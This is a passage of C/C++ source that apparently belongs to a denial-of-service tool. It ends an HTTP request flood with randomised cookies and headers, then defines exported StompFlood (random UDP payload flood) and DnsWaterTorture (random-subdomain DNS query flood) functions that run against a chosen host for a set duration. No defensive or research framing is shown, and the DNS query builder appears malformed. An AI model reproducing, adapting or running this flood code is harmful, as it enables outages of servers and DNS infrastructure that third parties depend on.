		memcpy(Req+Off, "\r\nAccept: ", 10); Off += 10;
		memcpy(Req+Off, Ac, strlen(Ac)); Off += strlen(Ac);
		memcpy(Req+Off, "\r\nReferer: ", 11); Off += 11;
		memcpy(Req+Off, Rf, strlen(Rf)); Off += strlen(Rf);
		if (RngFast() & 1) { memcpy(Req+Off, "\r\nCookie: ", 10); Off+=10; int Cl=4+(int)(RngFast()%32); for (int Ci=0;Ci<Cl;Ci++) Req[Off++]=(char)('a'+(RngFast()%26)); }
		char Xhdr[64]; int Xl = 5+(int)(RngFast()%20);
		memcpy(Xhdr, "X-", 2); for (int Xi=2;Xi<Xl;Xi++) Xhdr[Xi]=(char)('a'+(RngFast()%26)); Xhdr[Xl]=0;
		memcpy(Req+Off, "\r\n", 2); Off+=2;
		memcpy(Req+Off, Xhdr, Xl); Off+=Xl;
		memcpy(Req+Off, ": ", 2); Off+=2;
		int Vl=3+(int)(RngFast()%16); for (int Vi=0;Vi<Vl;Vi++) Req[Off++]=(char)('a'+(RngFast()%26));
		memcpy(Req+Off, "\r\n\r\n", 4); Off+=4;
		syscall(SYS_write, S, Req, Off);
		syscall(SYS_close, S);
	}
	return 0;
}

extern "C" int StompFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	unsigned char Plds[64][256]; int Sizes[64];
	for (int I = 0; I < 64; I++) {
		Sizes[I] = 32 + (int)(RngFast() % 224);
		for (int J = 0; J < Sizes[I]; J++) Plds[I][J] = (unsigned char)(RngFast() & 0xFF);
	}
	const void *Pls[64]; int Lens[64];
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		for (int I = 0; I < 64; I++) { Pls[I] = Plds[I]; Lens[I] = Sizes[I]; }
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int DnsWaterTorture(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port > 0 ? Port : 53);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	int Hl = 0; while (Host[Hl] && Hl < 250) Hl++;
	unsigned char Plds[64][256]; int Sizes[64];
	const void *Pls[64]; int Lens[64];
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		for (int I = 0; I < 64; I++) {
			unsigned char *P = Plds[I]; int Off = 0;
			P[Off++] = (RngFast()>>8)&0xFF; P[Off++]=RngFast()&0xFF;
			P[Off++]=0x01;P[Off++]=0x00; P[Off++]=0x00;P[Off++]=0x01;
			P[Off++]=0x00;P[Off++]=0x00; P[Off++]=0x00;P[Off++]=0x00;
			P[Off++]=0x00;P[Off++]=0x00;
			int Sl = 4+(int)(RngFast()%12);
			for (int Si=0;Si<Sl;Si++) P[Off++]=(unsigned char)('a'+(RngFast()%26));
			P[Off++]=0;
			for (int Di=0;Di<Hl;Di++) P[Off++]=Host[Di];
			P[Off++]=0;
			P[Off++]=0x00;P[Off++]=0xFF; P[Off++]=0x00;P[Off++]=0x01;
			Sizes[I] = Off;
		}
		for (int I = 0; I < 64; I++) { Pls[I] = Plds[I]; Lens[I] = Sizes[I]; }
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}
